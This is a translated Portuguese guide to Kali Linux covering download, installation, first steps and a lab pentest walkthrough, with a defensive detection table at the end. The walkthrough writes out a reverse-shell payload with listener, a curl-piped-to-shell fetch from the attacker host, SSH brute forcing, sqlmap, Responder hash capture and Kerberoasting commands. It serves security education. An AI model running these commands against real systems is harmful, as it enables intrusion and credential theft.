---
title: "Kali Linux: o que é, download, instalação e como usar"
description: "Kali Linux: qual versão baixar, como instalar no PC, VirtualBox e pendrive e os comandos para um teste de invasão completo, da varredura ao Active Directory."
image: /kali-linux-distribuzione-pentest-ethical-hacking.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - Kali Linux
  - Penetration Testing
  - Ethical Hacking
  - Offensive Security
  - Security Tools
slug: kali-linux-download-instalacao
keyword: kali linux
ai_label: translated
---
Kali Linux é uma distribuição Linux gratuita, baseada no Debian e desenvolvida pela Offensive Security para testes de invasão, perícia forense e estudo de segurança. O jeito mais simples de começar é a máquina virtual já pronta: você baixa, abre no VirtualBox ou no VMware e entra com `kali` / `kali`. Bastam 2 GB de RAM para o desktop, o ideal são 8 se você usar o Burp Suite. Os comandos aqui valem para o Kali 2026.4, a versão mais recente em 31 de dezembro de 2026.

## Kali Linux: o que é e para que serve

O Kali reúne num só sistema centenas de ferramentas de segurança já configuradas. Foi criado em 2013, depois do BackTrack, e é mantido pela mesma organização das certificações OSCP, OSEP e OSWE. Serve para:

- pentest de redes, aplicações web e sistemas, com autorização do dono;
- avaliação de vulnerabilidades, ou seja, encontrar e classificar as fraquezas;
- **perícia forense e engenharia reversa** de discos, memória e programas;
- **CTF e estudo** em plataformas como HackTheBox e TryHackMe.

Não foi pensado como sistema do dia a dia, e os desenvolvedores não recomendam para quem não conhece Linux. Você pode começar mesmo assim se usar numa máquina virtual e aprender antes os comandos Linux essenciais.

Três coisas para saber logo:

- **É legal** instalar e usar. É crime atacar sistemas alheios sem permissão: no Brasil vale o artigo 154-A do Código Penal.
- **Não deixa você anônimo**: não esconde o endereço IP.
- **Não faz de você um hacker**: escolher a ferramenta e entender o resultado continua sendo tarefa sua.

> Use essas ferramentas só em sistemas seus, em laboratório ou com autorização por escrito.

## Kali Linux download: qual versão baixar

Baixe o Kali só no [site oficial](https://www.kali.org/get-kali/). Se você está começando, escolha **Virtual Machines**; para instalar em um disco, baixe a Kali Linux ISO **Installer**.

| Onde você quer usar | O que baixar | O que saber antes |
| --- | --- | --- |
| VirtualBox, VMware, Hyper-V | Virtual Machines | A escolha certa para começar |
| Disco do PC | ISO Installer de 64 bits | Precisa de 20 GB; a instalação guiada apaga o disco |
| Pendrive | ISO Live Boot | Ao reiniciar você perde as alterações, se não preparar a persistência |
| Windows, sem VirtualBox | Kali para WSL | Sem ataques Wi-Fi |
| Mac com chip Apple | ISO Installer ARM64 | Roda em máquina virtual, por exemplo com o UTM |
| Raspberry Pi | Imagem ARM do seu modelo | Precisa ser gravada num microSD de pelo menos 16 GB |
| Celular Android | Kali NetHunter | As funções dependem do root |

Antes de usar, confira se a ISO está íntegra. No Linux e no macOS:

```bash
shasum -a 256 kali-linux-2026.4-installer-amd64.iso
```

No Windows:

```cmd
certutil -hashfile kali-linux-2026.4-installer-amd64.iso sha256
```

O resultado tem que ser idêntico ao hash indicado no site. Se mudar nem que seja um caractere, baixe o arquivo de novo. Para ter certeza de que a lista de hashes também vem mesmo do Kali, confira a assinatura dela: com a chave oficial já importada, `gpg --verify SHA256SUMS.gpg SHA256SUMS` tem que responder “Good signature”.

## Como instalar Kali Linux

### VirtualBox e VMware: a máquina já pronta

1. Extraia o arquivo baixado com o 7-Zip.
2. No VirtualBox clique em **Adicionar** e escolha o arquivo `.vbox`. No VMware clique em **Open a Virtual Machine** e escolha o arquivo `.vmx`.
3. Reserve pelo menos 2 GB de RAM.
4. Inicie e entre com o usuário `kali` e a senha `kali`.
5. Crie um snapshot: se quebrar algo, você volta atrás em um minuto.

Se a máquina não iniciar, ative a virtualização (Intel VT-x ou AMD-V) na BIOS; se a tela der problema, desligue a aceleração 3D.

Para testes de Wi-Fi em máquina virtual é preciso um adaptador USB que suporte modo monitor e injeção de pacotes.

### Kali Linux portable: a versão live em pendrive

É preciso um pendrive de pelo menos 8 GB, que será apagado. Abra o Etcher, escolha a ISO Live com **Flash from file**, indique o pendrive com **Select target** e clique em **Flash!**. Depois reinicie e escolha o pendrive no menu de inicialização. Se o computador recusar, desligue o Secure Boot nas configurações do firmware.

Para guardar arquivos e configurações é preciso uma partição de persistência, criada à parte; depois, na inicialização, escolha **Live USB Persistence**.

### Kali Linux no Windows com WSL

Abra o PowerShell como administrador:

```powershell
wsl --install --distribution kali-linux
```

Reinicie o computador: no primeiro boot o Kali pede para criar usuário e senha. O sistema é mínimo, então as ferramentas são instaladas depois, com os metapacotes. Comece pelo terminal; se quiser também o desktop, no WSL 2 existe o Win-KeX:

```bash
sudo apt update
sudo apt install -y kali-win-kex
kex --win -s
```

### Kali Linux no Docker

Se você já tem o Docker, um comando abre um terminal do Kali em poucos segundos:

```bash
docker run --tty --interactive kalilinux/kali-rolling
```

A imagem é quase vazia: dentro do container instale as ferramentas de que precisa, por exemplo `apt update && apt -y install kali-linux-headless`. Serve para um teste rápido pelo terminal. Para o desktop, o Wi-Fi ou um laboratório completo, continua melhor a máquina virtual.

### Instalação em disco e dual boot com Windows

Salve antes seus arquivos em outro lugar: um erro nas partições pode apagar tudo. Para manter também o Windows, desative a inicialização rápida, libere pelo menos 20 GB e, no Installer, escolha a opção guiada que usa o maior espaço contínuo. O Secure Boot precisa ficar desligado, porque o kernel do Kali não é assinado. Quando aparecer a pergunta sobre o GRUB, escolha você mesmo o disco: sem esse passo o Kali não inicia.

### Kali Linux em português

Não existe uma ISO só em português: no Installer, escolha o idioma do sistema na primeira tela. Essa escolha é separada do layout do teclado, que na máquina já pronta é americano. Para trocar o layout (por exemplo, para ABNT2), faça assim:

```bash
sudo dpkg-reconfigure keyboard-configuration
sudo dpkg-reconfigure locales
```

No segundo menu selecione `pt_BR.UTF-8` e depois reinicie.

### Mac e MacBook Pro

Com chip Apple, crie uma máquina virtual no UTM, escolha **Virtualize** e use a ISO Installer ARM64. Com processador Intel, é preciso a imagem de 64 bits para PC.

### Kali Linux no Android e no celular: NetHunter

| Edição | O que precisa | O que você ganha |
| --- | --- | --- |
| Rootless | Nenhum root | Terminal, pacotes do Kali e desktop |
| Lite | Celular com root | Além disso, app NetHunter e Metasploit com banco de dados |
| Completa | Root e kernel para o seu modelo | Além disso, injeção Wi-Fi e ataques HID, em que o celular se passa por um teclado |

Comece pela Rootless, que funciona sem root e não faz perder a garantia: os passos estão na [documentação do NetHunter](https://www.kali.org/docs/nethunter/). O root, por sua vez, reduz as proteções e pode anular a garantia.

## Como usar Kali Linux: os primeiros passos

### Senha padrão e atualização

A senha `kali` é pública: troque logo, depois atualize o sistema.

```bash
passwd
sudo apt update && sudo apt -y full-upgrade
```

Repita a atualização com regularidade, mas não durante um teste em andamento. Para saber qual versão você tem:

```bash
grep VERSION /etc/os-release
```

A 2026.4 saiu em 24 de dezembro de 2026, com o kernel 7.2 e cinco ferramentas novas. Se você já tem o Kali, não precisa de nova ISO: basta o comando de atualização.

### Instalar as ferramentas que faltam

Um metapacote instala um grupo inteiro de ferramentas. No WSL, comece pelo padrão:

```bash
sudo apt install -y kali-linux-default
```

Para uma única categoria use `kali-tools-web`, `kali-tools-passwords`, `kali-tools-wireless` ou `kali-tools-forensics`. Evite `kali-linux-everything`: ocupa muito espaço e deixa cada atualização mais lenta.

## Ferramentas do Kali Linux: qual usar em cada fase

Comece pela pergunta, não pela ferramenta. A ordem segue as fases de um ataque da Cyber Kill Chain.

- **O que está exposto?** [Nmap](/pt/artigos/nmap/) encontra hosts e portas; [Shodan](/pt/artigos/shodan/) mostra o que já está visível na Internet.
- **Há vulnerabilidades conhecidas?** OpenVAS e [Nessus](/pt/artigos/nessus/) as procuram com varreduras automáticas; os resultados depois precisam ser verificados. O Nessus não está nos repositórios do Kali: é preciso baixar do site da Tenable.
- **A aplicação web é segura?** [Burp Suite](/pt/artigos/burp-suite/) serve para examinar e alterar as requisições, SQLmap para verificar as SQL injections.
- **As senhas aguentam?** [Hashcat](/pt/artigos/hashcat/) e John the Ripper trabalham sobre os hashes, Hydra testa logins nos serviços de rede.
- **A vulnerabilidade é explorável?** Metasploit Framework reúne exploits e payloads.
- **O que passa pela rede?** [Wireshark](/pt/artigos/wireshark/) analisa o tráfego; Bettercap e Ettercap simulam um ataque man-in-the-middle em laboratório.
- **Até onde dá para chegar depois do acesso?** Impacket trabalha com os protocolos do Windows; NetExec, o sucessor do CrackMapExec, testa credenciais e permissões em muitos hosts de uma vez; Ligolo-ng e ProxyChains alcançam as redes internas.
- **O que aconteceu numa máquina?** Autopsy examina os discos, Volatility 3 a memória.
- **O que faz um binário?** Ghidra e GDB servem para a engenharia reversa.

## Comandos do Kali Linux: um pentest passo a passo

Aqui você encontra a cadeia completa, do primeiro contato até a rede interna. `192.0.2.10` é o alvo e `192.0.2.50` é o seu Kali: coloque os seus endereços. As máquinas de laboratório certas são as propositalmente vulneráveis, numa rede **Host-only** do VirtualBox, que ninguém alcança de fora.

![Da varredura ao domínio](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUxNCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtLYWxpIHwgTcOhcXVpbmEgYWx2byB8IENvbnRyb2xhZG9yIGRlIGRvbcOtbmlvJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFZhcnJlZHVyYSBkZSBwb3J0YXMgZSBzZXJ2acOnb3MmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgRXhwbG9pdCBvdSBzZW5oYSBlbmNvbnRyYWRhJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFJldmVyc2Ugc2hlbGwmcXVvdDssICZxdW90OzEgJmd0OyAzIHwgU29saWNpdGHDp8OjbyBkZSB0aWNrZXRzJnF1b3Q7LCAmcXVvdDszICZndDsgMSB8IEhhc2ggcGFyYSB0ZXN0YXIgY29tIEhhc2hjYXQmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNTE0IiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMDAiIHgyPSIxMDEuMzMzIiB5Mj0iNTAyIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjEwMCIgeDI9IjI4MCIgeTI9IjUwMiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iMTAwIiB4Mj0iNDU4LjY2NyIgeTI9IjUwMiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjYyLjcyMTUiIHk9IjExNCIgd2lkdGg9IjI1NS44OSIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIxMzYiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjEuIFZhcnJlZHVyYSBkZSBwb3J0YXMgZTwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIxNTkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPnNlcnZpw6dvczwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjE4NiIgeDI9IjI3NiIgeTI9IjE4NiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMzcuODc2MSIgeT0iMjEwIiB3aWR0aD0iMzA1LjU4MSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyMzIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIEV4cGxvaXQgb3Ugc2VuaGEgZW5jb250cmFkYTwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjI1OSIgeDI9IjI3NiIgeTI9IjI1OSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTAzLjM2IiB5PSIyODMiIHdpZHRoPSIxNzQuNjEzIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjMwNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gUmV2ZXJzZSBzaGVsbDwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMzMyIiB4Mj0iMTA1LjMzMyIgeTI9IjMzMiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTU5LjE4MSIgeT0iMzU2IiB3aWR0aD0iMjQxLjYzOCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjM3OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gU29saWNpdGHDp8OjbyBkZSB0aWNrZXRzPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iNDA1IiB4Mj0iNDU0LjY2NyIgeTI9IjQwNSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTE3LjM4NyIgeT0iNDI5IiB3aWR0aD0iMzI1LjIyNiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQ1MSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NS4gSGFzaCBwYXJhIHRlc3RhciBjb20gSGFzaGNhdDwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjQ3OCIgeDI9IjEwNS4zMzMiIHkyPSI0NzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5LYWxpPC90ZXh0PgogIDxyZWN0IHg9IjE5OC42NjciIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI2OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+TcOhcXVpbmEgYWx2bzwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNzYiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkNvbnRyb2xhZG9yPC90ZXh0PgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjgxLjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPmRlIGRvbcOtbmlvPC90ZXh0Pgo8L3N2Zz4K)

### Varredura: encontrar máquinas, portas e serviços

```bash
# Máquinas ligadas na rede
sudo nmap -sn 192.0.2.0/24
# Todas as portas TCP, depois os detalhes só das abertas
sudo nmap -p- -oA ports 192.0.2.10
sudo nmap -sC -sV -p 21,80,445 -oA services 192.0.2.10
# Exploits públicos para a versão encontrada
searchsploit "vsftpd 2.3.4"
```

`-sV` reconhece programa e versão, `-sC` roda os scripts básicos, `-oA` salva tudo em arquivo. Um resultado do searchsploit é uma hipótese: a distribuição pode ter corrigido a falha sem mudar o número da versão. As outras opções estão no guia do [Nmap](/pt/artigos/nmap/).

### Ataque a um site

Procure primeiro as páginas ocultas, depois teste os parâmetros. As listas de palavras ficam em `/usr/share/seclists`, depois de `sudo apt install seclists`.

```bash
# Páginas e pastas ocultas
ffuf -u http://192.0.2.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.bak -fc 404
# Arquivos perigosos e configurações fracas
nikto -host http://192.0.2.10
# SQL injection: lista dos bancos de dados, a partir de uma requisição salva no Burp Suite
sqlmap -r request.txt --batch --dbs
```

Um `.bak` costuma ser a cópia de um arquivo PHP com a senha do banco de dados dentro. Os testes manuais são feitos com o [Burp Suite](/pt/artigos/burp-suite/); o resto está no guia do SQLmap.

### Ataque às senhas

```bash
# A lista rockyou deve ser extraída uma única vez
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
# Tentativas de login no SSH, quatro por vez, parando na primeira senha certa
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.0.2.10
# Hashes já obtidos: a busca acontece no seu computador
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

Hydra faz barulho e pode bloquear contas: confira antes o limite de tentativas. John e [Hashcat](/pt/artigos/hashcat/), por outro lado, trabalham no seu computador e o alvo não percebe.

### Exploit e reverse shell

Um **reverse shell** é um terminal do alvo que se conecta a você. Você prepara o arquivo, fica em escuta e executa o arquivo na máquina de laboratório.

```bash
# Arquivo para Linux que se conecta ao seu Kali na porta 4444
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.50 LPORT=4444 -f elf -o shell.elf
# Escuta no seu Kali
nc -lvnp 4444
# Pasta atual disponível via web, para baixar o arquivo do alvo
python3 -m http.server 8000
```

Se a versão encontrada tiver um módulo pronto, o Metasploit faz tudo sozinho: `msfconsole -q`, depois `search`, `use`, `set RHOSTS` e `run`.

### Escalonamento de privilégios: de usuário a root

Depois de entrar, quase sempre você é um usuário comum. Estes comandos, rodados no alvo, procuram o caminho para virar root:

```bash
# Quem você é e o que pode executar como root
id
sudo -l
# Programas que rodam com as permissões do dono
find / -perm -4000 -type f 2>/dev/null
# Verificação automática: LinPEAS, baixado do seu Kali
curl http://192.0.2.50:8000/linpeas.sh | sh
```

O LinPEAS vem com `sudo apt install peass` e fica em `/usr/share/peass/linpeas`: inicie o servidor web a partir dessa pasta. Em vermelho e amarelo ele marca os caminhos mais prováveis.

### Windows e Active Directory

```bash
# Captura dos hashes NetNTLMv2 na rede
sudo responder -I eth0 -v
# Pastas compartilhadas legíveis com um usuário encontrado
nxc smb 192.0.2.0/24 -u user -p 'Password1' --shares
# Kerberoasting: tickets dos serviços, para testar depois com Hashcat
impacket-GetUserSPNs lab.local/user:'Password1' -dc-ip 192.0.2.20 -request
# Mapa dos caminhos até Domain Admin
bloodhound-python -d lab.local -u user -p 'Password1' -ns 192.0.2.20 -c All --zip
# Terminal remoto, se o usuário puder usar WinRM
evil-winrm -i 192.0.2.10 -u user -p 'Password1'
```

A ordem é a de um ataque real: primeiro um usuário qualquer, depois os serviços com senhas fracas, por fim o caminho até o administrador do domínio. Cada etapa tem o seu guia: Responder, Impacket e NetExec, o sucessor do CrackMapExec.

Se da máquina tomada você enxergar outra rede, o Ligolo-ng ou o ProxyChains levam você até lá. No fim anote comando, horário e resultado: sem isso não dá para escrever o relatório.

## Como detectar ataques feitos com Kali e se defender

Não dá para bloquear o Kali: o que dá para reconhecer é o que as ferramentas dele fazem, e elas rodam também em outros lugares.

| Ataque | O que você vê nos logs | Primeira defesa |
| --- | --- | --- |
| Varredura | Uma única origem sonda muitas portas ou muitos hosts | Reduzir os serviços expostos e atualizar os demais |
| Brute force | Muitos logins falhos, depois um bem-sucedido | Autenticação multifator e limite de tentativas |
| Ataque web | Rajadas de parâmetros anômalos e erros | Corrigir a aplicação e filtrar as requisições |
| Man-in-the-middle | O endereço MAC do gateway muda | Dynamic ARP Inspection nos switches |
| Captura de hashes NTLM | Respostas LLMNR e NBT-NS inesperadas | Desativar os dois protocolos, explorados pelo Responder |

Reúna os logs num ponto central e teste os alertas com uma varredura autorizada: se nada disparar, a regra precisa ser corrigida. Para treinar do lado da defesa existe o **Kali Purple**, uma ISO separada com ferramentas como Suricata, Zeek e Elastic Security.

Proteja também o seu Kali, que tem credenciais e relatórios. Este comando mostra as portas em escuta e o programa que as abre:

```bash
sudo ss -tulpn
```

## Perguntas frequentes sobre Kali Linux

### Posso usar o Kali Linux como sistema principal?

Pode, mas não compensa: ele foi feito para testes, não para o uso do dia a dia. Mantenha o seu sistema e abra o Kali em máquina virtual.

### É melhor Kali Linux, Parrot OS ou Ubuntu?

Kali se você se prepara para as certificações Offensive Security ou faz testes de invasão. Parrot OS tem ferramentas parecidas e serve melhor para uso geral. Ubuntu é bom para aprender Linux.

### Bastam 4 GB de RAM no computador?

Para a Live por USB, sim. Para uma máquina virtual é pouco, porque ela divide a memória com o sistema que a hospeda.

### Hackers profissionais usam o Kali Linux?

Sim, é muito usado em pentests e em treinamentos, mas não é obrigatório: as mesmas ferramentas rodam em outras distribuições.

### Preciso saber programar?

Para começar, não: antes vêm o terminal e as redes. Bash e Python ficam úteis para automatizar uma verificação ou entender um exploit.

## Fontes

- [Kali Linux: imagens oficiais, instalação e requisitos](https://www.kali.org/get-kali/)
- [Kali Linux: notas de lançamento, para quem serve, usuários e metapacotes](https://www.kali.org/docs/introduction/should-i-use-kali-linux/)
- [Kali NetHunter: edições para Android](https://www.kali.org/docs/nethunter/)
